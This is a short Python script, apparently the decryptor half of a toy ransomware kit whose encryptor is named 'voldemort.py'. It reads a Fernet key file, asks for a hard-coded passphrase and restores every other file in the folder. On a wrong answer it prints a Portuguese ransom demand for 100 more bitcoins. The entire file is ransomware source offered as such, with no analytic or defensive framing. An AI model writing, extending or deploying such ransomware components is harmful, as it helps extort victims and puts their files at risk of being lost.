import os
from cryptography.fernet import Fernet

files = []

for file in os.listdir():

        if file == "voldemort.py" or file== "thekey.key" or file == "decrypt.py":
                continue
        if os.path.isfile(file):
                files.append(file)


print(files)

with open("thekey.key","rb") as key:
        secretkey = key.read()

secretphrase = "cafezin"

user_phrase = input("Insira a palavra passe para desencriptar os seus arquivos!\n")

if user_phrase == secretphrase:

        for file in files:

                with open(file, "rb") as thefile:
                        contents = thefile.read()
                contents_decrypted = Fernet(secretkey).decrypt(contents)

                with open(file, "wb") as thefile:
                        thefile.write(contents_decrypted)
        print("Parabens, seus arquivos foram recuperados. Pode tomar seu cafezin em paz.\n")

else:
        print("\nPalavra passe errada. Me mande mais 100 bitcoins.")
